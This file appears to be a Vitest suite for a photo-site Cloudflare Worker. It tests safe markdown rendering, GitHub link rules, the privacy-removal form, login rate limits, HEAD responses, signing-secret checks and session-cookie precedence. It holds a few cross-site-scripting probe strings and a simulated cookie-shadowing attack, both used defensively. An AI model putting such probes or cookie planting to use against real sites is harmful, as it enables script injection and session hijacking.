    const { html } = renderMarkdown('| | |\n|---|---|\n| **Prazo** | 3 dias |');
    expect(html).not.toContain('<thead>');
    expect(html).toContain('<table><tbody><tr><td><strong>Prazo</strong></td><td>3 dias</td></tr></tbody></table>');
  });

  it('turns a bare address into a link, under the same rules as a labelled one', async () => {
    const de = (/** @type {string} */ md) => renderMarkdown(md).html;
    expect(de('Canal: <https://www.gov.br/anpd/>.'))
      .toBe('<p>Canal: <a href="https://www.gov.br/anpd/" target="_blank" rel="noopener noreferrer">www.gov.br/anpd</a>.</p>');
    expect(de('<https://exemplo.com/?a=1&b=2>')).toContain('href="https://exemplo.com/?a=1&amp;b=2"');
    // As negações continuam valendo: GitHub e o que não é https viram texto.
    expect(de('<https://support.github.com>')).toBe('<p>support.github.com</p>');
    for (const ruim of ['<javascript:alert(1)>', '<http://exemplo.com>', '<https://exemplo.com" onmouseover="x>', '<img src=x>']) {
      expect(de(ruim), ruim).not.toMatch(/<(?!\/?p>)/);
    }
    // Nenhum documento publicado mostra o endereço entre sinais de menor e maior.
    for (const doc of LEGAL_DOCS) expect(renderMarkdown(doc.markdown).html, doc.slug).not.toContain('&lt;https://');
    expect(await (await get('/legal/direitos-do-titular')).text()).toContain('<a href="https://www.gov.br/anpd/" target="_blank"');
  });

  it('underlines the links inside the text of the documents', async () => {
    expect(await (await get('/legal/relatorio-de-impacto')).text()).toMatch(/\.doc a\{text-decoration:underline/);
  });

  it('wraps words wider than the phone, so the page never scrolls sideways', async () => {
    // A linha de assinatura dos modelos e os endereços compridos do ECA Digital
    // alargavam a página inteira no celular (6.18.4). A tabela, que rola na
    // própria caixa, tem de continuar com as colunas na largura dela.
    const body = await (await get('/legal/autorizacao-de-imagem')).text();
    expect(body).toContain('.doc{overflow-wrap:break-word}');
    expect(body).not.toContain('overflow-wrap:anywhere');
  });

  // O título curto do menu e o do documento saíam um embaixo do outro, em dois
  // <h1> (6.18.4). Fica o do documento, no topo, com a âncora que ele já tinha.
  it('gives every document a single title, its own, at the top of the page', async () => {
    for (const doc of LEGAL_DOCS) {
      const body = await (await get('/legal/' + doc.slug)).text();
      const titulos = [...body.matchAll(/<h1\b([^>]*)>([\s\S]*?)<\/h1>/g)];
      expect(titulos.length, doc.slug).toBe(1);
      expect(titulos[0][2], doc.slug).toBe(/^# (.+)$/m.exec(doc.markdown)?.[1]);
      expect(titulos[0][1], doc.slug).toMatch(/^ class="doc-title" id="[a-z0-9-]+"$/);
      expect(body.indexOf('<h1'), doc.slug).toBeLessThan(body.indexOf('<article class="doc">'));
    }
  });

  // O rodapé compartilhado carrega o link de código-fonte — a única exceção
  // permitida. A asserção útil não é "nenhum github.com na página", e sim
  // "nenhum além desse". Removemos a âncora permitida e exigimos que não sobre
  // nada, o que também pega o caso de alguém trocar o rótulo do rodapé por um
  // segundo link.
  const ALLOWED_GITHUB_ANCHOR =
    '<a href="https://github.com/lucafchala/fotos" target="_blank" rel="noopener" class="legal-link">Código-fonte</a>';

  it('sends no visitor to GitHub from any legal page, except the footer source link', async () => {
    // A regra é sobre LINKS, não sobre a string. Os documentos citam
    // "github.com" em prosa (explicando justamente esta regra), e isso é texto
    // inerte. Testar a substring crua reprovaria a documentação correta e
    // empurraria para "consertar" o texto em vez do comportamento — então a
    // asserção percorre os href de verdade.
    for (const p of ['/legal', ...LEGAL_DOCS.map(d => '/legal/' + d.slug), '/privacidade', '/termos', '/suporte', '/']) {
      const res = await get(p);
      expect(res.status, p).toBe(200);
      const body = await res.text();

      // Comparação por HOST, resolvendo cada href contra a origem do site.
      // `h.includes('github.com')` erraria nos dois sentidos: aprovaria
      // `https://github.com.exemplo.com/` (host de outra pessoa, que passa por
      // conter a substring no lugar certo do teste) e reprovaria
      // `https://exemplo.com/?ref=github.com` (host inocente). O invariante é
      // sobre para onde o clique leva, então quem responde é o host.
      const hosts = [...body.matchAll(/href="([^"]*)"/g)].map(m => {
        try { return new URL(m[1], 'https://fotos.lucafchala.com').host; } catch { return ''; }
      });
      const ghLinks = hosts.filter(h => h === 'github.com' || h.endsWith('.github.com'));
      expect(ghLinks, `${p}: links para o GitHub`).toEqual(['github.com']);

      // E o único permitido é mesmo o do rodapé de código-fonte.
      expect(body.split(ALLOWED_GITHUB_ANCHOR).length - 1, `${p}: âncora de código-fonte`).toBe(1);
    }
  });

  it('keeps the source-code link in the footer — the one allowed exception', async () => {
    const body = await (await get('/')).text();
    expect(body).toContain('https://github.com/lucafchala/fotos');
    expect(body).toContain('Código-fonte');
  });

  it('404s an unknown document instead of rendering an empty page', async () => {
    expect((await get('/legal/nao-existe')).status).toBe(404);
  });

  it('lists every document in the sitemap', async () => {
    const xml = await (await get('/sitemap.xml')).text();
    for (const doc of LEGAL_DOCS) expect(xml, doc.slug).toContain(`/legal/${doc.slug}</loc>`);
  });

  it('links every document from the trust center', async () => {
    const body = await (await get('/legal')).text();
    for (const doc of LEGAL_DOCS) expect(body, doc.slug).toContain(`href="/legal/${doc.slug}"`);
  });
});

// ---------------------------------------------------------------------------
describe('envio completo dos formulários públicos', () => {
  // Estes testes existem por causa de um defeito real: o handler de remoção
  // lia `body.formToken` enquanto o cliente enviava `form_token`. Com o
  // SIGNING_SECRET configurado, TODO pedido de remoção levava 403 — o canal
  // que a LGPD exige, morto em silêncio. Abrir o modal no browser não pegava:
  // só um envio de ponta a ponta pega.
  function kv(initial = {}) {
    const store = new Map(Object.entries({ events: '[]', ...initial }));
    return { async get(k) { return store.has(k) ? store.get(k) : null; }, async put(k, v) { store.set(k, v); },
      async delete(k) { store.delete(k); }, async list() { return { keys: [], list_complete: true }; }, _store: store };
  }
  // O carimbo dos e-mails espera a janela de 1 s do KV (tests/helpers/pedidos.js).
  beforeEach(() => { relogioAdiantavel(); });
  afterEach(() => { vi.restoreAllMocks(); });
  const ctx = { waitUntil: () => {} };
  const EVENTS = JSON.stringify([{
    id: 'e1', slug: 'evento', title: 'Evento', accessType: 'public',
    driveUrl: 'https://drive.google.com/x', driveUrlInstagram: '', visible: true, comingSoon: false,
    photos: [], thumbnailUrl: '', photosAlert: { active: false, addedAt: null, expiresAfterHours: 24 },
  }]);

  const env = () => ({
    FOTOS: kv({ events: EVENTS }),
    // Comprimento realista: abaixo do piso de SIGNING_SECRET_MIN_LENGTH o
    // código recusa a chave e o token de formulário deixa de ser exigido —
    // este teste passaria a validar o caminho SEM assinatura sem avisar.
    SIGNING_SECRET: 'segredo-de-teste-longo-o-suficiente-32',
    TURNSTILE_SECRET_KEY: 'ts',
  });

  const postRemoval = (e, body) => worker.fetch(new Request('https://fotos.lucafchala.com/api/removal-request', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Sec-Fetch-Site': 'same-origin', 'CF-Connecting-IP': '9.9.9.9' },
    body: JSON.stringify(body),
  }), e, ctx);

  it('avisa que um pedido de remoção ficou sem e-mail — direito do titular tem relógio', async () => {
    // O pedido é gravado antes do envio, então nada se perde. Mas o AVISO é o
    // que faz alguém agir dentro do prazo: sem ele, o pedido fica parado no
    // painel esperando que o dono resolva abrir a tela por conta própria.
    resetDegraded();
    const e = env();                       // sem RESEND_API_KEY
    const token = await signToken(e.SIGNING_SECRET, {
      purpose: 'form', scope: 'remocao', ttlSecs: FORM_TOKEN_TTL_SECS - FORM_TOKEN_MIN_AGE_SECS,
    });
    globalThis.fetch = async () => new Response(JSON.stringify({ success: true }), { status: 200 });
    const res = await postRemoval(e, {
      eventSlug: 'evento', method: 'number', value: '42',
      email: 'pessoa@example.com', phone: '11999999999',
      consent: true, turnstileToken: 'ok', form_token: token,
    });
    expect(res.status, await res.text()).toBe(200);   // o titular não é punido pelo nosso problema
    // e o pedido está salvo, que é o que impede a perda
    expect(pedidosGravados(e.FOTOS._store)).toHaveLength(1);
    const aviso = degradedHealth().find(d => /pedido de remoção/.test(d.label));
    expect(aviso, 'o dono precisa ser avisado').toBeTruthy();
    // E o aviso NÃO pode carregar o detalhe do erro: ele vem do corpo cru da
    // resposta da Resend, e o e-mail levava nome, e-mail, telefone e mensagem
    // de um titular exercendo direito sobre os próprios dados. O motivo fica no
    // `emailStatus` do pedido, que só o painel lê.
    expect(aviso.detail).not.toMatch(/pessoa@example\.com|11999999999/);
    resetDegraded();
  });

  // A Resend devolve o corpo cru no erro, e ele pode repetir os dados do titular.
  it('o aviso de degradação não carrega o corpo da resposta da Resend', async () => {
    resetDegraded();
    const e = { ...env(), RESEND_API_KEY: 'chave-de-teste', ADMIN_EMAIL: 'dono@site.test' };
    const token = await signToken(e.SIGNING_SECRET, {
      purpose: 'form', scope: 'remocao', ttlSecs: FORM_TOKEN_TTL_SECS - FORM_TOKEN_MIN_AGE_SECS,
    });
    globalThis.fetch = async url => (new URL(String(url)).host === 'api.resend.com'
      ? new Response('destinatario pessoa@example.com 11999999999 recusado', { status: 422 })
      : new Response(JSON.stringify({ success: true }), { status: 200 }));
    const res = await postRemoval(e, {
      eventSlug: 'evento', method: 'number', value: '42',
      email: 'pessoa@example.com', phone: '11999999999',
      consent: true, turnstileToken: 'ok', form_token: token,
    });
    expect(res.status).toBe(200);
    const avisos = degradedHealth().filter(d => /pedido de remoção/.test(d.label));
    expect(avisos.length).toBeGreaterThan(0);
    expect(JSON.stringify(avisos)).not.toMatch(/pessoa@example\.com|11999999999/);
    resetDegraded();
  });

  it('accepts a real removal request end to end', async () => {
    const e = env();
    // Token pré-envelhecido: o piso de idade é para automação, e aqui
    // simulamos alguém que preencheu o formulário com calma.
    const token = await signToken(e.SIGNING_SECRET, {
      purpose: 'form', scope: 'remocao', ttlSecs: FORM_TOKEN_TTL_SECS - FORM_TOKEN_MIN_AGE_SECS,
    });
    globalThis.fetch = async () => new Response(JSON.stringify({ success: true }), { status: 200 });

    const res = await postRemoval(e, {
      eventSlug: 'evento', method: 'number', value: '42',
      email: 'pessoa@example.com', phone: '11999999999',
      consent: true, turnstileToken: 'ok',
      form_token: token, // <- o nome que o cliente realmente envia
    });
    expect(res.status, await res.text()).toBe(200);

    // E o pedido foi mesmo gravado, não só aceito.
    const stored = pedidosGravados(e.FOTOS._store);
    expect(stored).toHaveLength(1);
    expect(stored[0].email).toBe('pessoa@example.com');
  });

  // Os dois envios (aviso ao dono e confirmação ao titular) saem em paralelo,
  // e cada um grava o próprio campo de status no pedido. O que o painel mostra
  // — e a única pista de por que um aviso não chegou — são essas strings, então
  // elas ficam presas aqui: falha de um envio não pode contaminar o status do
  // outro, nem derrubar o 200 que o titular recebe.
  it('grava o status de cada e-mail separadamente quando a Resend recusa', async () => {
    resetDegraded();
    const e = env();
    e.RESEND_API_KEY = 'chave-de-teste';
    const token = await signToken(e.SIGNING_SECRET, {
      purpose: 'form', scope: 'remocao', ttlSecs: FORM_TOKEN_TTL_SECS - FORM_TOKEN_MIN_AGE_SECS,
    });
    // Turnstile passa; a Resend recusa os dois envios. O destino é decidido
    // por `host`, não por substring: `includes('api.resend.com')` casaria
    // também com `api.resend.com.exemplo.com` — o mesmo erro que a revisão de
    // markdown já pegou uma vez, e que o CodeQL acusa como
    // js/incomplete-url-substring-sanitization.
    globalThis.fetch = async url => (new URL(String(url)).host === 'api.resend.com'
      ? new Response('quota exceeded', { status: 500 })
      : new Response(JSON.stringify({ success: true }), { status: 200 }));

    const res = await postRemoval(e, {
      eventSlug: 'evento', method: 'number', value: '42',
      email: 'pessoa@example.com', phone: '11999999999',
      consent: true, turnstileToken: 'ok', form_token: token,
    });
    expect(res.status, await res.text()).toBe(200);

    const [saved] = pedidosGravados(e.FOTOS._store);
    expect(saved.emailStatus).toMatch(/^error: /);
    expect(saved.confirmEmailStatus).toMatch(/^error: /);
    resetDegraded();
  });

  it('marca o aviso como skipped e a confirmação como nula sem RESEND_API_KEY', async () => {
    resetDegraded();
    const e = env(); // sem RESEND_API_KEY
    const token = await signToken(e.SIGNING_SECRET, {
      purpose: 'form', scope: 'remocao', ttlSecs: FORM_TOKEN_TTL_SECS - FORM_TOKEN_MIN_AGE_SECS,
    });
    globalThis.fetch = async () => new Response(JSON.stringify({ success: true }), { status: 200 });

    const res = await postRemoval(e, {
      eventSlug: 'evento', method: 'number', value: '42',
      email: 'pessoa@example.com', phone: '11999999999',
      consent: true, turnstileToken: 'ok', form_token: token,
    });
    expect(res.status, await res.text()).toBe(200);

    const [saved] = pedidosGravados(e.FOTOS._store);
    expect(saved.emailStatus).toBe('skipped: RESEND_API_KEY não configurada');
    expect(saved.confirmEmailStatus).toBeNull();
    resetDegraded();
  });

  it('still refuses a removal request with no token', async () => {
    const e = env();
    globalThis.fetch = async () => new Response(JSON.stringify({ success: true }), { status: 200 });
    const res = await postRemoval(e, {
      eventSlug: 'evento', method: 'number', value: '42',
      email: 'a@b.c', phone: '11999999999', consent: true, turnstileToken: 'ok',
    });
    expect(res.status).toBe(403);
  });

  it('refuses a removal request whose token was minted for the support form', async () => {
    const e = env();
    const wrong = await signToken(e.SIGNING_SECRET, {
      purpose: 'form', scope: 'suporte', ttlSecs: FORM_TOKEN_TTL_SECS - FORM_TOKEN_MIN_AGE_SECS,
    });
    globalThis.fetch = async () => new Response(JSON.stringify({ success: true }), { status: 200 });
    const res = await postRemoval(e, {
      eventSlug: 'evento', method: 'number', value: '42',
      email: 'a@b.c', phone: '11999999999', consent: true, turnstileToken: 'ok', form_token: wrong,
    });
    expect(res.status).toBe(403);
  });

  it('names the token field exactly as the client sends it', () => {
    // Guarda estrutural contra a recaída: se um lado renomear o campo, o outro
    // continua funcionando e o formulário morre em silêncio. Barato de fixar.
    expect(eventSource).toContain('form_token: REMOVAL_FORM_TOKEN');
    expect(servidor).toContain('body.form_token');
    expect(servidor).not.toContain('body.formToken');
  });
});

// ---------------------------------------------------------------------------
describe('rate limit do login não se auto-sabota', () => {
  // Relógio parado no meio de uma janela. A janela da rajada é fixa e
  // alinhada ao relógio (10 min: xx:00, xx:10…); com o relógio de verdade,
  // um teste que caía na virada via a contagem zerar no meio das tentativas —
  // na CI de 11/10/2026, às 12:30:00, passaram 8 antes e 10 depois, e o
  // "≤ 10" falhou com 18 sem nada de errado no código.
  beforeEach(() => {
    vi.useFakeTimers({ toFake: ['Date'] });
    vi.setSystemTime(Date.parse('2026-10-11T12:25:00Z'));
  });
  afterEach(() => { vi.useRealTimers(); });

  function kv() {
    const store = new Map();
    let writes = 0;
    return {
      async get(k) { return store.has(k) ? store.get(k) : null; },
      async put(k, v) { writes++; store.set(k, v); },
      async delete(k) { store.delete(k); },
      async list() { return { keys: [], list_complete: true }; },
      get writes() { return writes; },
      _store: store,
    };
  }
  const post = pw => new Request('https://fotos.lucafchala.com/dashboard/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'Sec-Fetch-Site': 'same-origin', 'CF-Connecting-IP': '7.7.7.7' },
    body: new URLSearchParams({ password: pw }).toString(),
  });

  it('tentativa já barrada não custa escrita nenhuma', async () => {
    // `noteFailedLogin` faz leitura + escrita em KV. Contabilizar tentativa já
    // barrada deixava um flood de POSTs não autenticados gastar escrita à toa —
    // e o rate limit em si já nem toca no KV desde a migração para DO.
    const FOTOS = kv();
    const env = withDurableObjects({ FOTOS, ADMIN_PASSWORD: 'Senha-Longa-De-Teste!' });
    const ctx = { waitUntil: p => p };

    for (let i = 0; i < 12; i++) await worker.fetch(post('errada'), env, ctx);
    const afterBurst = FOTOS.writes;

    for (let i = 0; i < 40; i++) await worker.fetch(post('errada'), env, ctx);
    const extra = FOTOS.writes - afterBurst;

    expect(extra, 'tentativas já barradas não podem custar escrita').toBe(0);
  });

  it('o limite diário é 60: a 61ª do dia é recusada mesmo com a senha certa', async () => {
    const tenta = async jaGastas => {
      const env = withDurableObjects({ FOTOS: kv(), ADMIN_PASSWORD: 'Senha-Longa-De-Teste!' });
      const diario = env.RATELIMIT.get(env.RATELIMIT.idFromName('login-day:7.7.7.7'));
      for (let i = 0; i < jaGastas; i++) await diario.check(60, 86400);
      const res = await worker.fetch(post('Senha-Longa-De-Teste!'), env, { waitUntil: p => p });
      return res.headers.get('Set-Cookie') || '';
    };
    expect(await tenta(59)).toContain('__Host-session=');
    expect(await tenta(60)).not.toContain('__Host-session=');
  });

  it('does not let blocked attempts eat the daily budget', async () => {
    // O limite diário (60) existe para conter a força bruta sustentada. Se
    // tentativas já barradas pela rajada também o consumissem, ele acabaria dez
    // vezes mais rápido e trancaria o dono do painel por 24 h — um IP de NAT
    // compartilhado fazia isso em um minuto.
    const FOTOS = kv();
    const env = withDurableObjects({ FOTOS, ADMIN_PASSWORD: 'Senha-Longa-De-Teste!' });
    const ctx = { waitUntil: p => p };

    for (let i = 0; i < 200; i++) await worker.fetch(post('errada'), env, ctx);

    const diario = env.RATELIMIT._instances.get('login-day:7.7.7.7');
    expect(diario, 'contador diário deve existir').toBeTruthy();
    expect(diario.ctx.storage._map.get('w').contagem, 'só o que passou pela rajada conta no orçamento diário')
      .toBeLessThanOrEqual(10);
  });
});

// ---------------------------------------------------------------------------
// HEAD
// ---------------------------------------------------------------------------
describe('HEAD responde como GET', () => {
  function kv() {
    const store = new Map([['events', '[]']]);
    return { async get(k) { return store.has(k) ? store.get(k) : null; }, async put(k, v) { store.set(k, v); },
      async delete(k) { store.delete(k); }, async list() { return { keys: [], list_complete: true }; } };
  }
  const ctx = { waitUntil: () => {} };
  const req = (p, method) => worker.fetch(
    new Request('https://fotos.lucafchala.com' + p, { method }), { FOTOS: kv() }, ctx);

  // Todas as rotas casam com `method === 'GET'`, então antes disto um HEAD caía
  // direto no 404: `GET /` devolvia 200 e `HEAD /` devolvia 404 na MESMA URL.
  // Para monitor de uptime e verificador de link — que pedem HEAD justamente
  // para não baixar o corpo — o site inteiro parecia fora do ar.
  it('gives HEAD the same status as GET on every public route', async () => {
    for (const p of ['/', '/legal', '/privacidade', '/termos', '/suporte', '/sobre',
                     '/robots.txt', '/sitemap.xml', '/manifest.json', '/legal/registro-de-operacoes']) {
      const g = await req(p, 'GET');
      const h = await req(p, 'HEAD');
      expect(h.status, `${p}: HEAD tem de ter o status do GET`).toBe(g.status);
      expect(g.status, `${p}: a rota tem de existir para o teste valer algo`).toBe(200);
    }
  });

  it('keeps the security headers on HEAD, including the CSP nonce', async () => {
    const h = await req('/', 'HEAD');
    // Foi exatamente isto que derrubou o deploy: o smoke test lê os cabeçalhos
    // com `curl -sI`, caía na resposta 404 (que não tem script inline, logo não
    // tem nonce) e acusava a CSP. O sintoma apontava para a política; a causa
    // era o método.
    expect(h.headers.get('Content-Security-Policy')).toMatch(/'nonce-/);
    expect(h.headers.get('X-Content-Type-Options')).toBe('nosniff');
    expect(h.headers.get('Content-Type')).toMatch(/text\/html/);
  });

  it('sends no body on HEAD', async () => {
    expect(await (await req('/', 'HEAD')).text()).toBe('');
    expect((await (await req('/', 'GET')).text()).length).toBeGreaterThan(500);
  });

  it('still 404s HEAD on a route that does not exist', async () => {
    expect((await req('/nao-existe-mesmo', 'HEAD')).status).toBe(404);
  });
});

// ---------------------------------------------------------------------------
// Estado do SIGNING_SECRET
// ---------------------------------------------------------------------------
describe('SIGNING_SECRET: criado não é o mesmo que configurado', () => {
  const bom = 'x'.repeat(SIGNING_SECRET_MIN_LENGTH);

  // `wrangler secret put` aceita valor vazio sem reclamar. Quem roda o comando
  // fica convencido de que resolveu, e o painel — se ele olhasse só para a
  // existência da variável — concordaria. Um segredo criado vazio tem de ser
  // tratado como segredo nenhum.
  it('treats an empty or whitespace-only secret as absent', () => {
    for (const v of ['', '   ', '\n']) {
      expect(signingSecretProblem({ SIGNING_SECRET: v }), JSON.stringify(v)).not.toBeNull();
    }
    expect(signingSecretProblem({})).not.toBeNull();
  });

  // O painel da Cloudflare NÃO mostra o valor de um secret. Quando o nome
  // aparece na lista e o site lê vazio, esta mensagem é a única coisa capaz de
  // dizer se o binding não chegou ou se chegou em branco — e as duas situações
  // pedem ações opostas (criar vs. recriar colando o valor). Uma mensagem que
  // junta as duas é meio diagnóstico, e foi assim que a primeira versão
  // desperdiçou um ciclo de investigação.
  it('tells apart a missing binding from one that arrived empty', () => {
    const naoExiste = signingSecretProblem({});
    const vazio = signingSecretProblem({ SIGNING_SECRET: '' });
    const branco = signingSecretProblem({ SIGNING_SECRET: '   ' });
    const curto = signingSecretProblem({ SIGNING_SECRET: 'abc' });

    expect(new Set([naoExiste, vazio, branco, curto]).size,
      'cada estado precisa de uma mensagem distinta').toBe(4);

    expect(naoExiste).toMatch(/NÃO EXISTE/);
    expect(vazio).toMatch(/EXISTE/);
    expect(vazio).toMatch(/VAZIO/);
    expect(branco).toMatch(/espaço em branco/);
    expect(curto).toMatch(/curto demais/);

    // E o texto tem de dizer o que fazer, não só o que está errado.
    expect(vazio).toMatch(/recrie/i);
    expect(naoExiste).toMatch(/Worker/);
  });

  // Pior que desligado: ligado com chave adivinhável. Um segredo curto cai numa
  // varredura offline a partir de um único token assinado, e a partir daí dá
  // para forjar nonce de Drive e token de formulário — com o painel dizendo que
  // a proteção está ativa.
  it('rejects a secret too short to be an HMAC key', () => {
    expect(signingSecretProblem({ SIGNING_SECRET: 'curto' })).toMatch(/curto demais/);
    expect(signingSecretProblem({ SIGNING_SECRET: 'x'.repeat(SIGNING_SECRET_MIN_LENGTH - 1) }))
      .toMatch(/curto demais/);
    expect(signingSecretProblem({ SIGNING_SECRET: bom })).toBeNull();
  });

  it('does not mint tokens with a rejected secret, and does with a good one', async () => {
    expect(await mintFormToken({ SIGNING_SECRET: '' }, 'suporte')).toBe('');
    expect(await mintFormToken({ SIGNING_SECRET: '   ' }, 'suporte')).toBe('');
    expect(await mintFormToken({ SIGNING_SECRET: 'curto' }, 'suporte')).toBe('');
    expect(await mintFormToken({ SIGNING_SECRET: bom }, 'suporte')).not.toBe('');
  });

  // Um newline colado por acidente no fim do valor não pode produzir uma chave
  // diferente da que a pessoa acha que configurou.
  it('normalises surrounding whitespace so a pasted newline is not a different key', async () => {
    const a = await mintFormToken({ SIGNING_SECRET: bom }, 'suporte');
    const b = await mintFormToken({ SIGNING_SECRET: `  ${bom}\n` }, 'suporte');
    expect(a).not.toBe('');
    expect(b).not.toBe('');
    // A chave é a mesma: o token assinado com o valor sujo vale com o limpo.
    expect((await verifyToken(bom, b, { purpose: 'form', scope: 'suporte', ttlSecs: FORM_TOKEN_TTL_SECS })).ok).toBe(true);
    // Tokens carregam expiração, então não são iguais byte a byte; o que precisa
    // bater é a chave. Um token assinado com um valor tem de validar no outro.
    const env = { SIGNING_SECRET: `  ${bom}\n` };
    const res = await worker.fetch(
      new Request('https://fotos.lucafchala.com/legal'), { ...env, FOTOS: {
        async get() { return null; }, async put() {}, async delete() {},
        async list() { return { keys: [], list_complete: true }; } } }, { waitUntil: () => {} });
    expect(res.status).toBe(200);
  });

  // O relatório e o uso têm de responder a mesma coisa. Se divergirem, o painel
  // fica verde sobre um segredo que o código de assinatura recusa — que é a
  // única falha desta lista capaz de passar despercebida para sempre.
  it('never reports signing as active when no token can be minted', async () => {
    for (const v of ['', '   ', '\n', 'curto', 'x'.repeat(SIGNING_SECRET_MIN_LENGTH - 1)]) {
      const relatado = signingSecretProblem({ SIGNING_SECRET: v }) === null;
      const funciona = (await mintFormToken({ SIGNING_SECRET: v }, 'suporte')) !== '';
      expect(relatado, `valor ${JSON.stringify(v)}: relatório e realidade divergem`).toBe(funciona);
    }
    const relatado = signingSecretProblem({ SIGNING_SECRET: bom }) === null;
    const funciona = (await mintFormToken({ SIGNING_SECRET: bom }, 'suporte')) !== '';
    expect(relatado).toBe(true);
    expect(funciona).toBe(true);
  });
});

// ---------------------------------------------------------------------------
// Achados da revisão de código
// ---------------------------------------------------------------------------
describe('precedência do cookie de sessão', () => {
  const TOKEN_NOVO = 'a'.repeat(64);
  const TOKEN_LIXO = 'b'.repeat(64);

  function kv(sessoes = {}) {
    const store = new Map(Object.entries(sessoes));
    return { async get(k) { return store.has(k) ? store.get(k) : null; },
      async put(k, v) { store.set(k, v); }, async delete(k) { store.delete(k); },
      async list() { return { keys: [], list_complete: true }; }, _store: store };
  }
  const req = cookie => new Request('https://fotos.lucafchala.com/dashboard', { headers: { Cookie: cookie, 'User-Agent': 'ua-de-teste' } });
  const sessaoValida = () => JSON.stringify({
    createdAt: Date.now(), lastSeenAt: Date.now(),
    fp: clientFingerprint(req('')),
  });

  // Um host vizinho de lucafchala.com consegue gravar `session=` de domínio,
  // mas NÃO `__Host-session` — é exatamente essa a garantia do prefixo. Com um
  // padrão único e `(?:__Host-)?`, `match()` devolvia a PRIMEIRA ocorrência e o
  // cookie do vizinho vencia: 64 hexadecimais quaisquer derrubavam o painel.
  it('prefers __Host-session over a legacy cookie a sibling host can write', async () => {
    const env = { FOTOS: kv({ [`admin_session:${TOKEN_NOVO}`]: sessaoValida() }) };
    const cookie = `session=${TOKEN_LIXO}; __Host-session=${TOKEN_NOVO}`;
    expect(await verifySession(env, req(cookie)), 'o cookie do vizinho não pode sombrear o nosso').toBe(true);
  });

  // Mesma raiz, sem atacante nenhum: quem tinha sessão aberta antes da migração
  // ficava em loop de login, porque o legado sombreava o cookie recém-emitido.
  it('does not let a stale legacy cookie shadow a freshly issued session', async () => {
    const env = { FOTOS: kv({ [`admin_session:${TOKEN_NOVO}`]: sessaoValida() }) };
    expect(await verifySession(env, req(`session=${TOKEN_LIXO}; __Host-session=${TOKEN_NOVO}`))).toBe(true);
    // ...e a ordem inversa no cabeçalho não pode mudar a resposta.
    expect(await verifySession(env, req(`__Host-session=${TOKEN_NOVO}; session=${TOKEN_LIXO}`))).toBe(true);
  });

  // O fallback saiu (#197): `session=` é o nome que um vizinho de domínio
  // planta, e nenhuma sessão legítima nesse formato sobrevive ao teto de 24 h.
  // Mesmo apontando para um registro válido, o cookie legado não autentica.
  it('recusa o cookie legado sozinho, mesmo apontando para uma sessão válida', async () => {
    const env = { FOTOS: kv({ [`admin_session:${TOKEN_NOVO}`]: sessaoValida() }) };
    expect(await verifySession(env, req(`session=${TOKEN_NOVO}`))).toBe(false);
  });

  // O valor legado 'valid' passava sem inatividade, impressão digital nem
  // prazo absoluto (#197). Agora é um registro ilegível como outro qualquer:
  // recusado e apagado.
  it("recusa e apaga o registro legado 'valid'", async () => {
    const store = kv({ [`admin_session:${TOKEN_NOVO}`]: 'valid' });
    expect(await verifySession({ FOTOS: store }, req(`__Host-session=${TOKEN_NOVO}`))).toBe(false);
    expect(store._store.has(`admin_session:${TOKEN_NOVO}`)).toBe(false);
  });

  // ------------------------------------------------------------------------
  // A correção acima chegou só ao verifySession. O logout e a troca de senha
  // ficaram com o padrão único `(?:__Host-)?session=`, então os TRÊS
  // discordavam sobre qual token o pedido apresentava — e são os três que
  // decidem o destino da mesma sessão. Os testes abaixo afirmam a concordância,
  // não a implementação: é a divergência entre leitores que já custou duas
  // regressões, e ela volta na hora em que alguém reescrever um regex sozinho.
  // ------------------------------------------------------------------------
  it('o leitor único resolve o mesmo token para todos os chamadores', () => {
    const cookie = `session=${TOKEN_LIXO}; __Host-session=${TOKEN_NOVO}`;
    expect(sessionTokenFromCookie(cookie)).toBe(TOKEN_NOVO);
    // Ordem no cabeçalho não pode mudar a resposta.
    expect(sessionTokenFromCookie(`__Host-session=${TOKEN_NOVO}; session=${TOKEN_LIXO}`)).toBe(TOKEN_NOVO);
    // Sem `__Host-`, não há token (#197).
    expect(sessionTokenFromCookie(`session=${TOKEN_NOVO}`)).toBe(null);
    // Sem cookie de sessão nenhum.
    expect(sessionTokenFromCookie('outra=coisa')).toBe(null);
    expect(sessionTokenFromCookie('')).toBe(null);
  });

  // O delete do logout É a revogação (ver SECURITY.md). Apagando o registro do
  // cookie legado, o cookie saía do browser mas o token de verdade seguia
  // aceito até o TTL de 24 h — logout que diz ter saído e não revoga nada.
  it('logout revoga a sessão do __Host-, não a do cookie legado plantado', async () => {
    const store = kv({
      [`admin_session:${TOKEN_NOVO}`]: sessaoValida(),
      [`admin_session:${TOKEN_LIXO}`]: sessaoValida(),
    });
    await handleLogout(
      new Request('https://fotos.lucafchala.com/dashboard/logout', {
        method: 'POST',
        headers: { Cookie: `session=${TOKEN_LIXO}; __Host-session=${TOKEN_NOVO}` },
      }),
      { FOTOS: store },
      { waitUntil() {} },
    );
    expect(store._store.has(`admin_session:${TOKEN_NOVO}`), 'a sessão real tem de ser revogada').toBe(false);
  });

  // Espelho do anterior: a varredura preservava o token apontado pelo cookie
  // legado e apagava o do próprio admin — trocar a senha deslogava quem trocou.
  it('a troca de senha preserva a sessão do __Host-, não a do cookie legado', async () => {
    const store = kv({
      admin_password: await hashPassword('senha atual de teste 2026'),
      [`admin_session:${TOKEN_NOVO}`]: sessaoValida(),
      [`admin_session:${TOKEN_LIXO}`]: sessaoValida(),
    });
    store.list = async () => ({
      keys: [{ name: `admin_session:${TOKEN_NOVO}` }, { name: `admin_session:${TOKEN_LIXO}` }],
      list_complete: true,
    });
    const cookie = `session=${TOKEN_LIXO}; __Host-session=${TOKEN_NOVO}`;
    const res = await handleChangePassword(
      new Request('https://fotos.lucafchala.com/api/settings/password', {
        method: 'PUT',
        headers: { Cookie: cookie, 'Content-Type': 'application/json', 'User-Agent': 'ua-de-teste' },
        body: JSON.stringify({ atual: 'senha atual de teste 2026', password: 'uma-senha-longa-e-boa-42' }),
      }),
      { FOTOS: store },
      { waitUntil() {} },
    );
    expect(res.status).toBe(200);
    expect(store._store.has(`admin_session:${TOKEN_NOVO}`), 'a sessão de quem trocou a senha sobrevive').toBe(true);
    expect(store._store.has(`admin_session:${TOKEN_LIXO}`), 'a sessão do cookie plantado é revogada').toBe(false);
  });
});

// `admin_session:*` é o único dos quatro portões de forma que
// validava campo a campo em vez do registro inteiro de uma vez: um `lastSeen`
// de forma inesperada (string, objeto) falhava só o `typeof === 'number'` e a
